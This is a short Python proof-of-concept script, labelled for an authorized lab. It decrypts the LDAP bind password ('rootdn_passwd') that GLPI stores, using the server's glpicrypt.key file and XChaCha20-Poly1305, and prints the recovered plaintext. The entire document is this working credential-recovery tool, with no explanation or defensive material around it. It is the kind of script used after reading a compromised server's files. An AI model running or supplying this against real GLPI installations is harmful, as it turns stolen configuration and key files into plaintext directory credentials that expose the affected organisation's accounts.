#!/usr/bin/env python3
"""Authorized-lab PoC: decrypt GLPI XChaCha20-Poly1305 secret with glpicrypt.key."""
import argparse
import base64

from nacl.bindings import crypto_aead_xchacha20poly1305_ietf_decrypt


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("blob", help="base64 rootdn_passwd value")
    ap.add_argument("keyfile", help="path to glpicrypt.key")
    args = ap.parse_args()

    key = open(args.keyfile, "rb").read()
    raw = base64.b64decode(args.blob)
    nonce, ct = raw[:24], raw[24:]
    try:
        pt = crypto_aead_xchacha20poly1305_ietf_decrypt(ct, nonce, nonce, key)
    except Exception as exc:
        raise SystemExit(f"[-] decryption failed: {exc}")
    print("[+] plaintext:", pt.decode(errors="replace"))


if __name__ == "__main__":
    main()
